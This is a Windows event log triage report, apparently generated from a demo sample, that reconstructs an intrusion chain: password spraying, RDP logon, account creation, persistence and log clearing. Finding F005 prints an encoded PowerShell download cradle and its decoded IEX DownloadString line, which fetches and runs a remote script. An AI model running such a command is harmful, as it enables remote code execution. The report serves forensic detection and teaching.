# Windows event log triage report: DEMO-2026-001

Generated 2026-12-18T00:02:04Z by winlog-triage 0.1.0. Findings are leads for an examiner to verify against the cited records, not conclusions.

## Evidence

- **File:** `samples/compromise_story.jsonl`
- **SHA-256:** `5f0650c319e13781c4d4803ffa31dcfeb3ac5f9db8565ae881c0206ffdeb231d`
- **Events parsed:** 33 of 34 lines (1 rejected, listed at the end)
- **Time span (UTC):** 2026-12-01T01:50:00Z to 2026-12-01T02:25:00Z
- **Hosts:** WS-FIN-01 (30), FS-01 (3)

## Summary

**Critical:** 1 · **High:** 6 · **Medium:** 2 · **Low:** 1

| ID | Time (UTC) | Severity | Host | Finding | ATT&CK |
|---|---|---|---|---|---|
| F001 | 2026-12-01T01:56:00Z | low | WS-FIN-01 | New service installed: Service 'AdobeARMservice' -> "C:\Program Files (x86)\Common Files\Adobe\ARM\1.0\armsvc.exe" | T1543.003 |
| F002 | 2026-12-01T02:14:00Z | high | WS-FIN-01 | Password spraying: 14 failed logons from 203.0.113.45 against 6 account(s) in 104s | T1110.003 |
| F003 | 2026-12-01T02:14:00Z | critical | WS-FIN-01 | Successful logon after repeated failures: svc_backup logged on (RemoteInteractive (RDP)) from 203.0.113.45 after 14 failures | T1078 |
| F004 | 2026-12-01T02:16:40Z | medium | WS-FIN-01 | RDP logon from a public IP address: svc_backup via RDP from 203.0.113.45 | T1133 |
| F005 | 2026-12-01T02:19:00Z | high | WS-FIN-01 | Obfuscated or download-cradle PowerShell: svc_backup ran PowerShell that decodes to: IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.23/a.ps1') | T1059.001 |
| F006 | 2026-12-01T02:20:00Z | medium | WS-FIN-01 | User account created: svc_backup created account support_adm | T1136.001 |
| F007 | 2026-12-01T02:20:30Z | high | WS-FIN-01 | Account added to Administrators: svc_backup added WS-FIN-01\support_adm to Administrators | T1098 |
| F008 | 2026-12-01T02:22:00Z | high | WS-FIN-01 | New service installed: Service 'WinUpdateSvc' -> C:\ProgramData\winupd.exe (runs from a user-writable path or a script host) | T1543.003 |
| F009 | 2026-12-01T02:23:00Z | high | WS-FIN-01 | Scheduled task created: svc_backup created task \Microsoft\Windows\UpdateCheck running powershell.exe -w hidden -f C:\Users\Public\upd.ps1 | T1053.005 |
| F010 | 2026-12-01T02:25:00Z | high | WS-FIN-01 | Event log cleared: Security log cleared by svc_backup. Events before this point may be missing. | T1070.001 |

## Attack chain by ATT&CK tactic

Findings grouped by tactic, in ATT&CK matrix order, to show how far an intrusion got.

- **Initial Access:** F003 (T1078), F004 (T1133)
- **Execution:** F005 (T1059.001)
- **Persistence:** F001 (T1543.003), F006 (T1136.001), F008 (T1543.003), F009 (T1053.005)
- **Privilege Escalation:** F007 (T1098)
- **Defense Evasion:** F010 (T1070.001)
- **Credential Access:** F002 (T1110.003)

## Finding details

### F001. New service installed (low)

Service 'AdobeARMservice' -> "C:\Program Files (x86)\Common Files\Adobe\ARM\1.0\armsvc.exe".

- **Host:** WS-FIN-01
- **Window:** 2026-12-01T01:56:00Z to 2026-12-01T01:56:00Z
- **ATT&CK:** T1543.003, Persistence
- **Service:** `AdobeARMservice`
- **Image path:** `"C:\Program Files (x86)\Common Files\Adobe\ARM\1.0\armsvc.exe"`
- **Evidence records:** 52006

### F002. Password spraying (high)

14 failed logons from 203.0.113.45 against 6 account(s) in 104s.

- **Host:** WS-FIN-01
- **Window:** 2026-12-01T02:14:00Z to 2026-12-01T02:15:44Z
- **ATT&CK:** T1110.003, Credential Access
- **Source:** `203.0.113.45`
- **Accounts:** `admin, administrator, guest, jdoe, svc_backup, test`
- **External source:** `True`
- **Evidence records:** 52008, 52009, 52010, 52011, 52012, 52013, 52014, 52015, 52016, 52017, 52018, 52019, 52020, 52021

### F003. Successful logon after repeated failures (critical)

svc_backup logged on (RemoteInteractive (RDP)) from 203.0.113.45 after 14 failures.

- **Host:** WS-FIN-01
- **Window:** 2026-12-01T02:14:00Z to 2026-12-01T02:16:40Z
- **ATT&CK:** T1078, Initial Access
- **Account:** `svc_backup`
- **Source:** `203.0.113.45`
- **Logon id:** `0x7F2C11`
- **Failures before success:** `14`
- **Evidence records:** 52019, 52020, 52021, 52022

### F004. RDP logon from a public IP address (medium)

svc_backup via RDP from 203.0.113.45.

- **Host:** WS-FIN-01
- **Window:** 2026-12-01T02:16:40Z to 2026-12-01T02:16:40Z
- **ATT&CK:** T1133, Initial Access
- **Account:** `svc_backup`
- **Source:** `203.0.113.45`
- **Evidence records:** 52022

### F005. Obfuscated or download-cradle PowerShell (high)

svc_backup ran PowerShell that decodes to: IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.23/a.ps1').

- **Host:** WS-FIN-01
- **Window:** 2026-12-01T02:19:00Z to 2026-12-01T02:19:00Z
- **ATT&CK:** T1059.001, Execution
- **Command line:** `powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADgALgA1ADEALgAxADAAMAAuADIAMwAvAGEALgBwAHMAMQAnACkA`
- **Parent:** `C:\Windows\System32\cmd.exe`
- **Decoded command:** `IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.23/a.ps1')`
- **Indicators:** `-nop, -w hidden, downloadstring, iex`
- **Evidence records:** 52025

### F006. User account created (medium)

svc_backup created account support_adm.

- **Host:** WS-FIN-01
- **Window:** 2026-12-01T02:20:00Z to 2026-12-01T02:20:00Z
- **ATT&CK:** T1136.001, Persistence
- **New account:** `support_adm`
- **By:** `svc_backup`
- **Evidence records:** 52026

### F007. Account added to Administrators (high)

svc_backup added WS-FIN-01\support_adm to Administrators.

- **Host:** WS-FIN-01
- **Window:** 2026-12-01T02:20:30Z to 2026-12-01T02:20:30Z
- **ATT&CK:** T1098, Privilege Escalation
- **Group:** `Administrators`
- **Member:** `WS-FIN-01\support_adm`
- **By:** `svc_backup`
- **Evidence records:** 52027

### F008. New service installed (high)

Service 'WinUpdateSvc' -> C:\ProgramData\winupd.exe (runs from a user-writable path or a script host).

- **Host:** WS-FIN-01
- **Window:** 2026-12-01T02:22:00Z to 2026-12-01T02:22:00Z
- **ATT&CK:** T1543.003, Persistence
- **Service:** `WinUpdateSvc`
- **Image path:** `C:\ProgramData\winupd.exe`
- **Evidence records:** 52028

### F009. Scheduled task created (high)

svc_backup created task \Microsoft\Windows\UpdateCheck running powershell.exe -w hidden -f C:\Users\Public\upd.ps1.

- **Host:** WS-FIN-01
- **Window:** 2026-12-01T02:23:00Z to 2026-12-01T02:23:00Z
- **ATT&CK:** T1053.005, Persistence
- **Task:** `\Microsoft\Windows\UpdateCheck`
- **Command:** `powershell.exe -w hidden -f C:\Users\Public\upd.ps1`
- **Evidence records:** 52029

### F010. Event log cleared (high)

Security log cleared by svc_backup. Events before this point may be missing.

- **Host:** WS-FIN-01
- **Window:** 2026-12-01T02:25:00Z to 2026-12-01T02:25:00Z
- **ATT&CK:** T1070.001, Defense Evasion
- **Account:** `svc_backup`
- **Evidence records:** 52030

## Timeline of flagged events

| Time (UTC) | Host | Event | Record | Description | Findings |
|---|---|---|---|---|---|
| 2026-12-01T01:56:00Z | WS-FIN-01 | 7045 | 52006 | Service installed AdobeARMservice -> "C:\Program Files (x86)\Common Files\Adobe\ARM\1.0\armsvc.exe" | F001 |
| 2026-12-01T02:14:00Z | WS-FIN-01 | 4625 | 52008 | Failed logon administrator from 203.0.113.45 | F002 |
| 2026-12-01T02:14:08Z | WS-FIN-01 | 4625 | 52009 | Failed logon admin from 203.0.113.45 | F002 |
| 2026-12-01T02:14:16Z | WS-FIN-01 | 4625 | 52010 | Failed logon svc_backup from 203.0.113.45 | F002 |
| 2026-12-01T02:14:24Z | WS-FIN-01 | 4625 | 52011 | Failed logon jdoe from 203.0.113.45 | F002 |
| 2026-12-01T02:14:32Z | WS-FIN-01 | 4625 | 52012 | Failed logon guest from 203.0.113.45 | F002 |
| 2026-12-01T02:14:40Z | WS-FIN-01 | 4625 | 52013 | Failed logon test from 203.0.113.45 | F002 |
| 2026-12-01T02:14:48Z | WS-FIN-01 | 4625 | 52014 | Failed logon administrator from 203.0.113.45 | F002 |
| 2026-12-01T02:14:56Z | WS-FIN-01 | 4625 | 52015 | Failed logon administrator from 203.0.113.45 | F002 |
| 2026-12-01T02:15:04Z | WS-FIN-01 | 4625 | 52016 | Failed logon admin from 203.0.113.45 | F002 |
| 2026-12-01T02:15:12Z | WS-FIN-01 | 4625 | 52017 | Failed logon svc_backup from 203.0.113.45 | F002 |
| 2026-12-01T02:15:20Z | WS-FIN-01 | 4625 | 52018 | Failed logon jdoe from 203.0.113.45 | F002 |
| 2026-12-01T02:15:28Z | WS-FIN-01 | 4625 | 52019 | Failed logon guest from 203.0.113.45 | F002 F003 |
| 2026-12-01T02:15:36Z | WS-FIN-01 | 4625 | 52020 | Failed logon test from 203.0.113.45 | F002 F003 |
| 2026-12-01T02:15:44Z | WS-FIN-01 | 4625 | 52021 | Failed logon administrator from 203.0.113.45 | F002 F003 |
| 2026-12-01T02:16:40Z | WS-FIN-01 | 4624 | 52022 | Logon svc_backup type RemoteInteractive (RDP) from 203.0.113.45 | F003 F004 |
| 2026-12-01T02:19:00Z | WS-FIN-01 | 4688 | 52025 | Process C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe by svc_backup | F005 |
| 2026-12-01T02:20:00Z | WS-FIN-01 | 4720 | 52026 | Account created support_adm | F006 |
| 2026-12-01T02:20:30Z | WS-FIN-01 | 4732 | 52027 | WS-FIN-01\support_adm added to Administrators | F007 |
| 2026-12-01T02:22:00Z | WS-FIN-01 | 7045 | 52028 | Service installed WinUpdateSvc -> C:\ProgramData\winupd.exe | F008 |
| 2026-12-01T02:23:00Z | WS-FIN-01 | 4698 | 52029 | Scheduled task created \Microsoft\Windows\UpdateCheck | F009 |
| 2026-12-01T02:25:00Z | WS-FIN-01 | 1102 | 52030 | Security log cleared | F010 |

## Rejected lines

- line 34: Expecting value: line 2 column 1 (char 51)
